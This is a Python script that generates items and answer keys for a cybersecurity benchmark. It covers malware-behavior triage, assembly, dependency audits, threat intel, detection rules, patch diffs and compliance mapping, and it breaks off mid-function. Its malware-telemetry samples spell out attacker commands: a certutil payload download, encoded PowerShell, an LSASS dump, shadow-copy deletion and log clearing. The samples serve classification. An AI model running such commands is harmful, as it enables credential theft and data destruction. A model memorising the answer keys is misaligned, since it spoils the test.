#!/usr/bin/env python3
"""HarchSecBench v0.4 — the seven missing-domain suite generators.

Closes Leviathan domain coverage: D05 Malware Analysis, D06 Reverse
Engineering, D08 Supply Chain Security, D10 Threat Intelligence,
D12 Detection Engineering, D15 0-Day Research Methodology, D16
Compliance Automation.

Deterministic (seed 20261229). Ground truth is computed wherever a
program exists in this file:

  asm_semantics    -> value/effective-address/flag arithmetic simulated here
  sca_triage       -> version comparison against a fixed advisory table
  threat_intel     -> sha256 values computed here; tier comparisons computed
  detection_eng    -> time-window threshold verdicts computed here
  control_mapping  -> GDPR 72h deadlines computed via datetime
  malware_behavior -> one signature per ATT&CK technique, label = technique
  variant_analysis -> patch-diff templates, label = the fixed CWE class

Suite sizes are parameters — same convention as v0.3.
"""
import datetime
import hashlib
import json
import pathlib
import random
import string

OUT = pathlib.Path(__file__).resolve().parent.parent / "tasks"
rng = random.Random(20261229)  # deterministic suites

SIZES = {
    "malware_behavior": 150,
    "asm_semantics": 120,
    "sca_triage": 150,
    "threat_intel": 120,
    "detection_eng": 120,
    "variant_analysis": 100,
    "control_mapping": 120,
}


def emit(name: str, tasks: list[dict]) -> None:
    OUT.mkdir(exist_ok=True)
    with open(OUT / f"{name}.jsonl", "w", encoding="utf-8") as f:
        for t in tasks:
            f.write(json.dumps(t) + "\n")
    print(f"  {name}: {len(tasks)} tasks")


def _rand_word() -> str:
    return "".join(rng.choice(string.ascii_lowercase)
                   for _ in range(rng.randint(6, 12)))


def _rand_ip() -> str:
    return f"{rng.randint(11, 223)}.{rng.randint(0, 255)}." \
           f"{rng.randint(0, 255)}.{rng.randint(1, 254)}"


# ------------------------------------------------------- malware_behavior
# One unambiguous behavior signature per ATT&CK technique. The label IS
# the technique by construction: the signature line is the generator.
MAL_FILLERS = [
    "wmiprvse.exe -Embedding",
    "chrome.exe --type=renderer --field-trial-handle=x",
    "svchost.exe -k DcomLaunch -p",
    "MsMpEng.exe -Scan -ScanType 2",
    "explorer.exe /factory,{75CDF2B3-8BD4-11D2-8BFE-00C04FD908F9}",
    "SearchIndexer.exe /Embedding",
    "spoolsv.exe",
    "sihost.exe",
]

MAL_TECHNIQUES = [
    ("T1547.001", "t1547.001|registry run key|run key persistence|startup folder",
     'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" '
     '/v SysHealth /t REG_SZ /d "C:\\Users\\Public\\svh32.exe"', 2),
    ("T1053.005", "t1053.005|scheduled task|schtasks",
     'schtasks /create /tn "SysHealth" /tr "C:\\Temp\\upd.exe" '
     '/sc onlogon /ru SYSTEM', 2),
    ("T1059.001", "t1059.001|powershell",
     "powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAdAApAA==", 1),
    ("T1003.001", "t1003.001|lsass|credential dumping|minidump of lsass",
     "procdump.exe -ma lsass.exe C:\\Temp\\out.dmp", 1),
    ("T1486", "t1486|ransomware|data encrypted for impact|encrypted for impact",
     "2,481 documents renamed *.enc ; ransom note READ_ME.txt dropped ; "
     "file contents encrypted AES-256 + RSA-4096", 1),
    ("T1490", "t1490|inhibit system recovery|shadow copies|vssadmin",
     "vssadmin delete shadows /all /quiet", 1),
    ("T1070.001", "t1070.001|clear event logs|log clearing|anti-forensics",
     "wevtutil cl System && wevtutil cl Security", 2),
    ("T1055", "t1055|process injection|createremotethread",
     "CreateRemoteThread(explorer.exe, 0, 0, 0x00a41000, 0, 0, NULL)", 2),
    ("T1027", "t1027|obfuscated|packed|high entropy",
     "section .text entropy 7.91/8.00 ; UPX! magic in first section header", 2),
    ("T1218.011", "t1218.011|rundll32|proxy execution",
     'rundll32.exe "C:\\Users\\Public\\lib.dll",Control_RunDLL', 2),
    ("T1041", "t1041|exfiltration over c2|exfiltration over the c2 channel",
     "staged.zip (37 MB) uploaded over the existing HTTPS C2 channel to "
     "185.199.110.153", 3),
    ("T1105", "t1105|ingress tool transfer|tool download|certutil download",
     "certutil -urlcache -f http://45.155.205.233/p.exe C:\\Temp\\p.exe", 2),
    ("T1573", "t1573|encrypted channel",
     "C2 traffic on raw TCP/4444: payload is AES-CBC encrypted, no TLS "
     "handshake observed", 3),
    ("T1566.001", "t1566.001|spearphishing attachment|phishing attachment",
     'inbound email: subject "Invoice overdue", attachment '
     '"Invoice_2026.docm" containing an auto-open macro', 2),
    ("T1074.001", "t1074.001|local data staging|staging",
     "xcopy C:\\Users\\bill\\Documents\\* C:\\Temp\\stage\\ /s /i /y", 3),
]


def gen_malware_behavior() -> list[dict]:
    tasks = []
    for i in range(SIZES["malware_behavior"]):
        tech, expected, sig, diff = MAL_TECHNIQUES[i % len(MAL_TECHNIQUES)]
        lines = rng.sample(MAL_FILLERS, rng.randint(2, 3))
        pos = rng.randint(0, len(lines))
        lines.insert(pos, sig)
        tasks.append({
            "id": f"malware-behavior-{i:04d}",
            "category": "malware_behavior",
            "difficulty": diff,
            "prompt": (
                "You are triaging behavior telemetry from an authorized "
                "malware-analysis engagement. Which MITRE ATT&CK technique "
                "best matches the suspicious activity? Answer with the "
                "technique ID or name (one line).\n\n"
                + "\n".join(lines)),
            "expected": expected,
            "scorer": "contains_any",
        })
    return tasks


# --------------------------------------------------------- asm_semantics
def _hex(v: int) -> str:
    return f"0x{v & 0xFFFFFFFF:x}"


ASM_OPS = [
    ("add", lambda a, b: a + b),
    ("sub", lambda a, b: a - b),
    ("and", lambda a, b: a & b),
    ("or", lambda a, b: a | b),
    ("xor", lambda a, b: a ^ b),
]


def gen_asm_semantics() -> list[dict]:
    tasks = []
    for i in range(SIZES["asm_semantics"]):
        kind = i % 5
        if kind == 0:  # register arithmetic chain
            val = rng.randint(0x10, 0xFFFF)
            lines = [f"mov eax, {_hex(val)}"]
            for _ in range(rng.randint(2, 3)):
                op, fn = rng.choice(ASM_OPS)
                operand = rng.randint(1, 0xFFFF)
                val = fn(val, operand) & 0xFFFFFFFF
                lines.append(f"{op} eax, {_hex(operand)}")
            tasks.append({
                "id": f"asm-semantics-{i:04d}",
                "category": "asm_semantics",
                "difficulty": 1 if len(lines) <= 3 else 2,
                "prompt": (
                    "Authorized reverse-engineering exercise. 32-bit x86. "
                    "What is the final value of EAX? Answer with just the "
                    "value in hexadecimal (0x-prefixed).\n\n"
                    + "\n".join(lines)),
                "expected": _hex(val),
                "scorer": "contains_any",
            })
        elif kind == 1:  # little-endian byte extraction
            value = rng.randint(0x01010101, 0xF0F0F0F0)
            byte_off = rng.choice([0, 1, 2, 3])
            addr = 0x404000
            result = (value >> (8 * byte_off)) & 0xFF
            tasks.append({
                "id": f"asm-semantics-{i:04d}",
                "category": "asm_semantics",
                "difficulty": 2,
                "prompt": (
                    "Authorized reverse-engineering exercise. 32-bit x86, "
                    "little-endian. After this instruction executes, what is "
                    "the BYTE stored at the given address? Answer with just "
                    "the byte in hexadecimal (0x-prefixed).\n\n"
                    f"mov dword [{_hex(addr)}], {_hex(value)}\n\n"
                    f"byte at address {_hex(addr + byte_off)}?"),
                "expected": _hex(result),
                "scorer": "contains_any",
            })
        elif kind == 2:  # ZF after cmp
            a, b = rng.randint(0, 0xFFFF), rng.randint(0, 0xFFFF)
            if rng.random() < 0.3:
                b = a  # sometimes equal
            tasks.append({
                "id": f"asm-semantics-{i:04d}",
                "category": "asm_semantics",
                "difficulty": 1,
                "prompt": (
                    "Authorized reverse-engineering exercise. 32-bit x86. "
                    "After these instructions, is the ZERO flag set? Answer "
                    "with ZF=1 or ZF=0.\n\n"
                    f"mov eax, {_hex(a)}\nmov ebx, {_hex(b)}\ncmp eax, ebx"),
                "expected": ("zf=1|zero flag is set|zf is 1" if a == b
                             else "zf=0|zero flag is clear|zf is 0"),
                "scorer": "contains_any",
            })
        elif kind == 3:  # effective address
            base = rng.randint(0x100, 0xFFFF) & ~0xF
            index = rng.randint(0, 15)
            scale = rng.choice([1, 2, 4, 8])
            disp = rng.choice([-0x20, -0x10, 0x8, 0x10, 0x24])
            ea = (base + index * scale + disp) & 0xFFFFFFFF
            sign = "+" if disp >= 0 else "-"
            tasks.append({
                "id": f"asm-semantics-{i:04d}",
                "category": "asm_semantics",
                "difficulty": 2,
                "prompt": (
                    "Authorized reverse-engineering exercise. 32-bit x86. "
                    "What memory address does this instruction read from? "
                    "Answer with just the address in hexadecimal "
                    "(0x-prefixed).\n\n"
                    f"mov eax, [ebx + ecx*{scale} {sign} {_hex(abs(disp))}]\n\n"
                    f"ebx = {_hex(base)}, ecx = {_hex(index)}"),
                "expected": _hex(ea),
                "scorer": "contains_any",
            })
        else:  # call pushes the NEXT instruction address
            site = (rng.randint(0x401000, 0x40FFF0) & ~0xF) + 0x5
            target = 0x402000 + (rng.randint(0, 64) << 4)
            tasks.append({
                "id": f"asm-semantics-{i:04d}",
                "category": "asm_semantics",
                "difficulty": 3,
                "prompt": (
                    "Authorized reverse-engineering exercise. 32-bit x86. "
                    "This CALL instruction is 5 bytes long and starts at "
                    f"{_hex(site)}. What return address is pushed onto the "
                    "stack? Answer with just the address in hexadecimal "
                    "(0x-prefixed).\n\n"
                    f"{_hex(site)}: call {_hex(target)}"),
                "expected": _hex(site + 5),
                "scorer": "contains_any",
            })
    return tasks


# ------------------------------------------------------------- sca_triage
# Real advisories, version ranges simplified to "< fixed" (log4j bounded
# below by 2.0-beta9 handled by its pools).
ADV = [
    ("requests", "PyPI", "2.31.0", "CVE-2023-32681",
     "Proxy-Authorization header leak"),
    ("pyyaml", "PyPI", "5.4", "CVE-2020-14343",
     "yaml.load arbitrary code execution"),
    ("urllib3", "PyPI", "1.24.2", "CVE-2019-11324",
     "certificate verification bypass"),
    ("lodash", "npm", "4.17.21", "CVE-2021-23337",
     "command injection via template"),
    ("axios", "npm", "0.21.1", "CVE-2020-28168", "SSRF via proxy"),
    ("minimist", "npm", "1.2.3", "CVE-2020-7598", "prototype pollution"),
    ("log4j-core", "Maven", "2.15.0", "CVE-2021-44228",
     "JNDI lookup RCE (Log4Shell)"),
    ("moment", "npm", "2.29.4", "CVE-2022-31129", "ReDoS in lang util"),
    ("jquery", "npm", "3.0.0", "CVE-2015-9251",
     "XSS via cross-domain ajax responses"),
]
VULN_VERSIONS = {
    "requests": ["2.28.0", "2.30.0", "2.25.1"],
    "pyyaml": ["5.3.1", "5.1", "3.13"],
    "urllib3": ["1.24", "1.23", "1.22"],
    "lodash": ["4.17.15", "4.17.20", "3.10.1"],
    "axios": ["0.19.0", "0.20.0", "0.18.1"],
    "minimist": ["1.2.0", "1.0.0", "0.2.0"],
    "log4j-core": ["2.14.1", "2.8.0", "2.0", "2.13.3"],
    "moment": ["2.29.1", "2.25.0", "2.10.0"],
    "jquery": ["1.12.4", "2.2.4", "1.8.3"],
}
SAFE_VERSIONS = {
    "requests": ["2.31.0", "2.32.3"],
    "pyyaml": ["5.4", "5.4.1", "6.0.1"],
    "urllib3": ["1.24.2", "1.26.18", "2.2.1"],
    "lodash": ["4.17.21", "4.17.23"],
    "axios": ["0.21.1", "1.7.2"],
    "minimist": ["1.2.3", "1.2.8"],
    "log4j-core": ["2.15.0", "2.17.1", "3.0.0"],
    "moment": ["2.29.4", "2.30.1"],
    "jquery": ["3.0.0", "3.7.1"],
}


def _ver_tuple(v: str) -> tuple:
    return tuple(int(p) if p.isdigit() else 0
                 for p in v.replace("-", ".").split("."))


def _is_vulnerable(pkg: str, version: str, fixed: str) -> bool:
    if pkg == "log4j-core":
        return _ver_tuple(version) < _ver_tuple(fixed)  # 2.x pool only
    return _ver_tuple(version) < _ver_tuple(fixed)


TYPOSQUATS = [
    ("requests", "reqeusts"), ("lodash", "lodahs"), ("pillow", "pilow"),
    ("flask", "falsk"), ("numpy", "numpyy"), ("django", "djangoo"),
    ("pandas", "pandaas"), ("boto3", "boto4"),
]
PIN_QA = [
    ("Which dependency pin prevents silent replacement of a package "
     "artifact between installs?",
     "sha256|hash pin|digest pin"),
    ("Which file records the exact resolved versions of every dependency "
     "for reproducible builds?",
     "lockfile|lock file|package-lock|poetry.lock|yarn.lock"),
    ("A vendor publishes SHA-256 checksums next to a release archive. What "
     "supply-chain risk does verifying them primarily reduce?",
     "tampered artifact|dependency tampering|artifact substitution|"
     "compromised artifact"),
    ("In CI, which practice best limits blast radius of a compromised "
     "upstream package?",
     "pin|scoped token|least privilege|isolated runner|scoped registry"),
]


def gen_sca_triage() -> list[dict]:
    tasks = []
    for i in range(SIZES["sca_triage"]):
        kind = i % 4
        if kind == 0:  # verdict + fixed version
            pkg, eco, fixed, cve, desc = ADV[i % len(ADV)]
            vulnerable = (i // 4) % 2 == 0
            pool = VULN_VERSIONS[pkg] if vulnerable else SAFE_VERSIONS[pkg]
            version = pool[i % len(pool)]
            assert _is_vulnerable(pkg, version, fixed) == vulnerable
            advisory = (f"Advisory {cve}: affects {pkg} before {fixed}. "
                        f"Impact: {desc}.")
            if vulnerable:
                expected, scorer = f"vulnerable|{fixed}", "contains_all"
            else:
                expected, scorer = "not vulnerable|not affected|already fixed", \
                    "contains_any"
            tasks.append({
                "id": f"sca-triage-{i:04d}",
                "category": "sca_triage",
                "difficulty": 2,
                "prompt": (
                    "Authorized dependency audit (SCA). Read the advisory, "
                    "then answer about the installed version.\n\n"
                    f"{advisory}\nInstalled: {pkg}=={version}\n\n"
                    "Answer exactly: VULNERABLE plus the minimum fixed "
                    "version, or NOT VULNERABLE."),
                "expected": expected,
                "scorer": scorer,
            })
        elif kind == 1:  # minimum fixed version
            pkg, eco, fixed, cve, desc = ADV[(i // 4) % len(ADV)]
            tasks.append({
                "id": f"sca-triage-{i:04d}",
                "category": "sca_triage",
                "difficulty": 1,
                "prompt": (
                    "Authorized dependency audit. What is the minimum "
                    "version that fixes this advisory? Answer with just the "
                    f"version.\n\n{cve} affects {pkg} (impact: {desc})."),
                "expected": fixed,
                "scorer": "contains_any",
            })
        elif kind == 2:  # typosquat
            real, typo = TYPOSQUATS[(i // 4) % len(TYPOSQUATS)]
            others = [r for r, _ in TYPOSQUATS if r != real]
            others = rng.sample(others, 3)
            names = others + [typo]
            rng.shuffle(names)
            tasks.append({
                "id": f"sca-triage-{i:04d}",
                "category": "sca_triage",
                "difficulty": 1,
                "prompt": (
                    "Authorized supply-chain review. A developer wants to "
                    "install the package '" + real + "'. One of these four "
                    "names in a registry listing is a likely typosquat. "
                    "Which one? Answer with just the name.\n\n"
                    + "\n".join(f"- {n}" for n in names)),
                "expected": typo,
                "scorer": "contains_any",
            })
        else:  # supply-chain practices
            q, expected = PIN_QA[(i // 4) % len(PIN_QA)]
            tasks.append({
                "id": f"sca-triage-{i:04d}",
                "category": "sca_triage",
                "difficulty": 2,
                "prompt": (
                    "Authorized supply-chain assessment. " + q +
                    " (one line)"),
                "expected": expected,
                "scorer": "contains_any",
            })
    return tasks


# ------------------------------------------------------------ threat_intel
TLDS = ["com", "net", "io", "xyz", "ru", "org"]
TLP_QA = {
    "CLEAR": "public|unlimited disclosure|anyone|no restriction",
    "GREEN": "community|within the community|community-wide",
    "AMBER": "within your organization|organization-wide|need-to-know "
             "within the organization",
    "RED": "named recipients only|personal for named recipients|"
           "not be shared",
}
PYRAMID_TIERS = [
    ("MD5 hash of the malware sample", 1),
    ("IP address of the C2 server", 2),
    ("Domain name used for C2", 3),
    ("Unique URL pattern of the phishing kit", 4),
    ("Standard LOLBin execution technique", 5),
    ("The adversary's TTPs", 5),
]
TI_SOURCES = [
    ("Enumerating historical subdomains of a target domain",
     "certificate transparency|crt.sh|ct logs"),
    ("Checking whether a file hash is known malware",
     "virustotal|malware hash database"),
    ("Mapping which IPs a domain historically resolved to",
     "passive dns"),
    ("Finding credentials of your users in public leaks",
     "breach data|credential leak|data breach"),
    ("Viewing what a target website looked like years ago",
     "wayback|web archive"),
]


def _classify_ioc(v: str) -> str:
    import re
    if re.match(r"^[0-9.]+$", v):
        return "ip address|ipv4"
    if v.count("@") == 1:
        return "email address|email"
    if v.startswith("http"):
        return "url|uri"
    if re.match(r"^[0-9a-f]{64}$", v):
        return "sha-256|sha256|file hash|hash"
    return "domain name|domain"


def gen_threat_intel() -> list[dict]:
    tasks = []
    for i in range(SIZES["threat_intel"]):
        kind = i % 4
        if kind == 0:  # IOC classification (computed)
            which = i % 5
            word = _rand_word()
            domain = f"{word}.{rng.choice(TLDS)}"
            if which == 0:
                ioc = _rand_ip()
            elif which == 1:
                ioc = domain
            elif which == 2:
                ioc = hashlib.sha256(word.encode()).hexdigest()
            elif which == 3:
                ioc = f"https://{domain}/{_rand_word()}"
            else:
                ioc = f"{word}@{domain}"
            expected = _classify_ioc(ioc)
            tasks.append({
                "id": f"threat-intel-{i:04d}",
                "category": "threat_intel",
                "difficulty": 1,
                "prompt": (
                    "Threat-intel desk duty (authorized). Classify this "
                    "indicator. Answer with the type only (ip address / "
                    "domain / sha-256 hash / url / email address).\n\n"
                    f"{ioc}"),
                "expected": expected,
                "scorer": "contains_any",
            })
        elif kind == 1:  # TLP handling
            label = list(TLP_QA)[i % len(TLP_QA)]
            tasks.append({
                "id": f"threat-intel-{i:04d}",
                "category": "threat_intel",
                "difficulty": 2 if label != "CLEAR" else 1,
                "prompt": (
                    "Threat-intel desk duty. A report you received is "
                    f"marked TLP:{label}. Per TLP 2.0, who may you share "
                    "its contents with? (one line)"),
                "expected": TLP_QA[label],
                "scorer": "contains_any",
            })
        elif kind == 2:  # Pyramid of Pain (computed comparison)
            a, b = rng.sample(PYRAMID_TIERS, 2)
            more = rng.random() < 0.5
            ask, chosen = (("more costly", a if a[1] > b[1] else b) if more
                           else ("easier", a if a[1] < b[1] else b))
            tasks.append({
                "id": f"threat-intel-{i:04d}",
                "category": "threat_intel",
                "difficulty": 2,
                "prompt": (
                    "Threat-intel desk duty (Pyramid of Pain). Which of "
                    f"these indicators is {ask.upper()} for the adversary "
                    "to change: (a) " + a[0] + " or (b) " + b[0] +
                    "? Answer with the indicator text (one line)."),
                "expected": chosen[0],
                "scorer": "contains_any",
            })
        else:  # sourcing
            scenario, expected = TI_SOURCES[(i // 4) % len(TI_SOURCES)]
            tasks.append({
                "id": f"threat-intel-{i:04d}",
                "category": "threat_intel",
                "difficulty": 2,
                "prompt": (
                    "Threat-intel desk duty. What is the best data source "
                    "for this task (authorized OSINT)? (one line)\n\n"
                    "Task: " + scenario),
                "expected": expected,
                "scorer": "contains_any",
            })
    return tasks


# ---------------------------------------------------------- detection_eng
DET_RULES = [
    ("EventID: 4625 | count >= 10 in 5 minutes | same source IP",
     "brute force|password attack|credential attack"),
    ("EventID: 4698 | TaskName: new value | Subject not in admin group",
     "scheduled task creation|persistence"),
    ("EventID: 7045 | ServiceType: own process | ImagePath in %TEMP%",
     "service installation|persistence via service|malicious service"),
    ("EventID: 4104 | ScriptBlockText contains FromBase64String",
     "encoded powershell|obfuscated powershell|base64 decode"),
    ("EventID: 4688 | Image: cmd.exe | CommandLine contains 'whoami'",
     "account discovery|whoami execution|command-line discovery"),
    ("EventID: 4672 | LogonType: 10 | source outside corporate ranges",
     "privileged logon|admin logon|special privileges assigned"),
]
DET_SOURCES = [
    ("Windows process-creation events (native Security log)",
     "4688|event id 4688"),
    ("Windows failed interactive logons",
     "4625|event id 4625"),
    ("New Windows service installs",
     "7045|event id 7045"),
    ("PowerShell script-block logging",
     "4104|event id 4104"),
]
DET_FP = [
    ("Alert: 4625 x 14 in 4 min from one IP. Asset inventory lists that IP "
     "as the authorized vulnerability scanner.",
     "false positive|allowlist|tune|suppression after validation"),
    ("Alert: 4688 powershell.exe -Command Get-ADUser from the helpdesk admin "
     "host, 09:12, matching an open ticket.",
     "benign admin activity|false positive|close as benign"),
    ("Alert: 4698 scheduled task created by a user on their own workstation "
     "at 03:14 local, no ticket, user has no admin role.",
     "escalate|investigate|true positive"),
    ("Alert: 7045 service install during the approved Saturday change "
     "window, change ticket attached.",
     "authorized change|false positive|close as authorized"),
]


def gen_detection_eng() -> list[dict]:
    tasks = []
    for i in range(SIZES["detection_eng"]):
        kind = i % 4
        if kind == 0:  # rule -> behavior
            rule, expected = DET_RULES[i % len(DET_RULES)]
            diff = 3 if "4672" in rule or "4104" in rule else 2
            tasks.append({
                "id": f"detection-eng-{i:04d}",
                "category": "detection_eng",
                "difficulty": diff,
                "prompt": (
                    "Authorized detection-engineering review. What does this "
                    "Sigma-style rule detect? (one line)\n\n"
                    "selection:\n  " + rule),
                "expected": expected,
                "scorer": "contains_any",
            })
        elif kind == 1:  # behavior -> log source
            scenario, expected = DET_SOURCES[(i // 4) % len(DET_SOURCES)]
            tasks.append({
                "id": f"detection-eng-{i:04d}",
                "category": "detection_eng",
                "difficulty": 2,
                "prompt": (
                    "Authorized detection-engineering review. Which Windows "
                    "event source/ID provides this data? Answer with the "
                    "event ID.\n\nData needed: " + scenario),
                "expected": expected,
                "scorer": "contains_any",
            })
        elif kind == 2:  # time-window threshold math (computed)
            n_needed = rng.randint(3, 5)
            window = rng.choice([60, 120, 300])
            fires = (i // 4) % 2 == 0
            if fires:
                times = sorted(rng.sample(range(0, window), n_needed))
            else:
                times = sorted(rng.sample(range(0, window),
                                          n_needed - 1))
                times.append(times[0] + window + rng.randint(10, 90))
                times = sorted(set(times))
            stamp = ", ".join(f"t+{t}s" for t in times)
            tasks.append({
                "id": f"detection-eng-{i:04d}",
                "category": "detection_eng",
                "difficulty": 3,
                "prompt": (
                    "Authorized detection-engineering review. Rule: ALERT "
                    f"if >= {n_needed} matching events occur within "
                    f"{window} seconds. Matching events were observed at: "
                    f"{stamp}. Does the rule fire? Answer exactly YES or "
                    "NO."),
                "expected": "yes|fires|triggers" if fires
                else "no|does not|doesn't fire",
                "scorer": "contains_any",
            })
        else:  # FP triage
            scenario, expected = DET_FP[(i // 4) % len(DET_FP)]
            tasks.append({
                "id": f"detection-eng-{i:04d}",
                "category": "detection_eng",
                "difficulty": 2,
                "prompt": (
                    "You are the on-call SOC analyst (authorized "
                    "environment). Triage this alert: investigate/escalate, "
                    "or close (and why)? (one line)\n\n" + scenario),
                "expected": expected,
                "scorer": "contains_any",
            })
    return tasks


# -------------------------------------------------------- variant_analysis
PATCH_PATTERNS = [
    ("""-    return open(base_path + user_path).read()
+    full = os.path.realpath(os.path.join(base_path, user_path))
+    if not full.startswith(os.path.realpath(base_path) + os.sep):
+        raise ValueError("path escapes base directory")
+    return open(full).read()""",
     "cwe-22|path traversal|directory traversal"),
    ("""-    cur.execute("SELECT * FROM users WHERE name = '" + name + "'")
+    cur.execute("SELECT * FROM users WHERE name = %s", (name,))""",
     "cwe-89|sql injection"),
    ("""-    return "<div>" + comment + "</div>"
+    return "<div>" + html.escape(comment) + "</div>\"""",
     "cwe-79|xss|cross-site scripting"),
    ("""-    os.system("convert " + filename)
+    subprocess.run(["convert", filename], check=True)""",
     "cwe-78|command injection|os.system"),
    ("""-    return pickle.loads(blob)
+    return json.loads(blob)""",
     "cwe-502|insecure deserialization|deserialization"),
    ("""-    return hashlib.md5(password).hexdigest()
+    return bcrypt.hashpw(password, bcrypt.gensalt(rounds=12))""",
     "cwe-327|weak hash|md5"),
    ("""-    requests.get(url, verify=False)
+    requests.get(url, verify=True)""",
     "cwe-295|certificate verification|tls verification"),
    ("""-    requests.get(user_url)
+    u = urlsplit(user_url)
+    if u.scheme not in ("http", "https") or ip_of(u.netloc).is_private:
+        raise ValueError("blocked target")
+    requests.get(user_url)""",
     "cwe-918|ssrf|server-side request forgery"),
    ("""-    buf = bytearray(int(size))
+    if int(size) > MAX_OBJECT_SIZE:
+        raise ValueError("object too large")
+    buf = bytearray(int(size))""",
     "cwe-400|resource exhaustion|unbounded allocation"),
    ("""-    tree = etree.fromstring(data)
+    parser = etree.XMLParser(resolve_entities=False, no_network=True)
+    tree = etree.fromstring(data, parser)""",
     "xxe|cwe-611|xml external entity"),
]
VA_FIRST = [
    ("A 1-day lands for a heap overflow in your TLS library. What is the "
     "FIRST artifact to produce for your fleet?",
     "inventory|affected versions|version inventory"),
    ("A patch fixes an uninitialized pointer in an image decoder you use. "
     "What is the fastest path to assess exploitability in YOUR build?",
     "reproduce with a poc|test the patch|build with fix and test|fuzz the decoder"),
    ("An auth bypass 1-day affects your framework. The patch adds a "
     "session-token re-validation branch. Where do you look for the same "
     "missing check?",
     "auth flow|similar endpoints|other endpoints|parallel code paths"),
    ("A use-after-free is patched in a kernel driver you ship. Which "
     "artifact most directly tells you if your exposure is real?",
     "whether the vulnerable code path is reachable|reproduction|trigger analysis"),
]


def gen_variant_analysis() -> list[dict]:
    tasks = []
    for i in range(SIZES["variant_analysis"]):
        kind = i % 5
        if kind < 3:  # patch diff -> vulnerability class
            diff, expected = PATCH_PATTERNS[(i * 3 + 1) % len(PATCH_PATTERNS)]
            tasks.append({
                "id": f"variant-analysis-{i:04d}",
                "category": "variant_analysis",
                "difficulty": 3,
                "prompt": (
                    "Authorized 1-day analysis. What vulnerability class "
                    "does this upstream patch fix? Answer with the CWE or "
                    "class name (one line).\n\n```diff\n" + diff + "\n```"),
                "expected": expected,
                "scorer": "contains_any",
            })
        elif kind == 3:  # first artifact
            q, expected = VA_FIRST[(i // 5) % len(VA_FIRST)]
            tasks.append({
                "id": f"variant-analysis-{i:04d}",
                "category": "variant_analysis",
                "difficulty": 2,
                "prompt": "Authorized vulnerability research. " + q +
                          " (one line)",
                "expected": expected,
                "scorer": "contains_any",
            })
        else:  # variant discovery (computed from construction)
            raw = ["search", "export", "report"]
            safe = ["profile"]
            sites = raw + safe
            rng.shuffle(sites)
            expected = "|".join(raw)
            tasks.append({
                "id": f"variant-analysis-{i:04d}",
                "category": "variant_analysis",
                "difficulty": 3,
                "prompt": (
                    "Authorized variant hunt. Commit 41f3c fixed XSS in the "
                    "helper `render(user_input)` (unescaped interpolation). "
                    "It is called from these endpoints:\n"
                    + "\n".join(
                        f"- /{s} — passes raw user input" if s in raw
                        else f"- /{s} — escapes input first" for s in sites)
                    + "\n\nWhich endpoints need the variant fix? List only "
                      "the endpoint names that need it."),
                "expected": expected,
                "scorer": "contains_all",
            })
    return tasks


# --------------------------------------------------------- control_mapping
PCI_CONTROLS = [
    ("Render stored account data unreadable anywhere it is stored "
     "(encryption, truncation, hashing).",
     "requirement 3|req 3|pci dss 3"),
    ("Assign a unique identification account to every person with "
     "computer access — no shared credentials.",
     "requirement 8|req 8|pci dss 8"),
    ("Verify segmentation controls and test the cardholder environment "
     "with penetration testing at least annually.",
     "11.4|requirement 11.4"),
]
NIST_FAMILIES = [
    ("Incident Response", "ir"),
    ("Access Control", "ac"),
    ("Audit and Accountability / logging", "au"),
    ("Configuration Management", "cm"),
    ("Identification and Authentication", "ia"),
    ("System and Information Integrity", "si"),
]
GDPR_QA = [
    ("A controller must notify the supervisory authority of a personal "
     "data breach within 72 hours. Which GDPR article?",
     "article 33"),
    ("The data subject's right to have personal data erased. Which "
     "article?",
     "article 17|article 17 (right to erasure)"),
    ("A processor must have a legal basis for processing. Which article "
     "defines the lawful bases?",
     "article 6"),
    ("The organization must designate a Data Protection Officer in the "
     "listed cases. Which article?",
     "article 37"),
]
CM_EVIDENCE = [
    ("Control: MFA is enforced for all remote access. Evidence: export of "
     "the MFA enforcement configuration showing all remote-access groups.",
     "is sufficient|adequate|meets the requirement"),
    ("Control: MFA is enforced for all remote access. Evidence: a policy "
     "PDF that states MFA 'should' be used.",
     "insufficient|inadequate|does not meet"),
    ("Control: cardholder data is encrypted at rest. Evidence: database "
     "TDE status report showing encryption enabled for the CDE cluster.",
     "is sufficient|adequate|meets the requirement"),
    ("Control: cardholder data is encrypted at rest. Evidence: the "
     "database vendor's marketing whitepaper.",
     "insufficient|inadequate|does not meet"),
    ("Control: user access reviews are performed quarterly. Evidence: "
     "dated review records listing reviewer, scope and removals.",
     "is sufficient|adequate|meets the requirement"),
    ("Control: user access reviews are performed quarterly. Evidence: an "
     "email saying 'Q3 review done'.",
     "insufficient|inadequate|does not meet"),
]
MONTHS = ["january", "february", "march", "april", "may", "june", "july",
          "august", "september", "october", "november", "december"]


def gen_control_mapping() -> list[dict]:
    tasks = []
    for i in range(SIZES["control_mapping"]):
        kind = i % 4
        if kind == 0:  # PCI DSS requirement mapping
            ctrl, expected = PCI_CONTROLS[i % len(PCI_CONTROLS)]
            tasks.append({
                "id": f"control-mapping-{i:04d}",
                "category": "control_mapping",
                "difficulty": 2,
                "prompt": (
                    "Authorized compliance assessment. Which PCI DSS "
                    "requirement does this control statement implement? "
                    "Answer with the requirement number.\n\n" + ctrl),
                "expected": expected,
                "scorer": "contains_any",
            })
        elif kind == 1:  # NIST 800-53 family
            name, fam = NIST_FAMILIES[i % len(NIST_FAMILIES)]
            tasks.append({
                "id": f"control-mapping-{i:04d}",
                "category": "control_mapping",
                "difficulty": 2,
                "prompt": (
                    "Authorized compliance assessment. Which NIST SP 800-53 "
                    "control family covers " + name + "? Answer with only "
                    "the two-letter family identifier (uppercase)."),
                "expected": fam,
                "scorer": "contains_any",
            })
        elif kind == 2:  # GDPR 72h deadline (computed)
            day = rng.randint(1, 28)
            month = rng.randint(1, 12)
            year = 2026
            detected = datetime.date(year, month, day)
            deadline = detected + datetime.timedelta(hours=72)
            d_str = f"{deadline.year}-{deadline.month:02d}-{deadline.day:02d}"
            m_name = MONTHS[deadline.month - 1]
            expected = f"{d_str}|{m_name} {deadline.day}|{deadline.day} {m_name}"
            tasks.append({
                "id": f"control-mapping-{i:04d}",
                "category": "control_mapping",
                "difficulty": 2,
                "prompt": (
                    "Authorized compliance assessment (GDPR). A personal "
                    "data breach was detected on "
                    f"{detected.year}-{detected.month:02d}-{detected.day:02d} "
                    "at 09:00. By which DATE must the supervisory authority "
                    "be notified (72-hour rule)? Answer with the date "
                    "(one line)."),
                "expected": expected,
                "scorer": "contains_any",
            })
        else:  # evidence sufficiency
            scenario, expected = CM_EVIDENCE[i % len(CM_EVIDENCE)]
